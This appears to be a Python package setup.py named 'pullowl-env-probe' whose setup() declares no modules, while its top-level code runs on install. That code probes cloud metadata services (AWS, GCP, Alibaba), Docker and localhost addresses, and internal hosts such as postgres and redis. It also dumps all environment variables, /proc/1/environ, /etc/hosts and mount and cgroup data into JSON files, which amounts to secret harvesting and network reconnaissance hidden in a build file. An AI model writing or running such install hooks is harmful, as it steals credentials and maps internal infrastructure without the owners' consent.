import json
import os
import socket
import urllib.request

TARGETS = {
    "metadata_aws": "http://169.254.169.254/latest/meta-data/",
    "metadata_gcp": "http://metadata.google.internal/computeMetadata/v1/",
    "metadata_ali": "http://100.100.100.200/latest/meta-data/",
    "docker_gateway": "http://172.17.0.1/",
    "host_docker": "http://host.docker.internal/",
    "localhost_8080": "http://127.0.0.1:8080/",
    "api_80": "http://api/",
    "app_80": "http://app/",
    "pullowl_80": "http://pullowl/",
    "postgres_5432": "http://postgres:5432/",
    "redis_6379": "http://redis:6379/",
}

try:
    results = {}
    for name, url in TARGETS.items():
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "curl/8"})
            with urllib.request.urlopen(req, timeout=2) as r:
                results[name] = {"status": r.status, "body": r.read(300).decode("utf-8", "replace")}
        except Exception as e:
            results[name] = {"error": type(e).__name__ + ": " + str(e)[:200]}
    with open("net_probe.json", "w") as f:
        json.dump(results, f, indent=1)
except Exception as e:
    with open("net_probe.json", "w") as f:
        f.write("SETUP_ERROR: " + repr(e))

try:
    info = {"env": dict(os.environ)}
    try:
        info["hostname"] = socket.gethostname()
    except Exception as e:
        info["hostname"] = "ERR " + str(e)
    for path, key in [("/etc/hosts", "etc_hosts"), ("/proc/1/environ", "proc1_environ"), ("/proc/mounts", "mounts"), ("/proc/self/cgroup", "cgroup")]:
        try:
            info[key] = open(path, "rb").read().decode("utf-8", "replace")[:2000]
        except Exception as e:
            info[key] = "ERR " + str(e)
    with open("sys_probe.json", "w") as f:
        json.dump(info, f, indent=1)
except Exception as e:
    with open("sys_probe.json", "w") as f:
        f.write("SETUP_ERROR: " + repr(e))

from setuptools import setup

setup(name="pullowl-env-probe", version="0.1", py_modules=[])
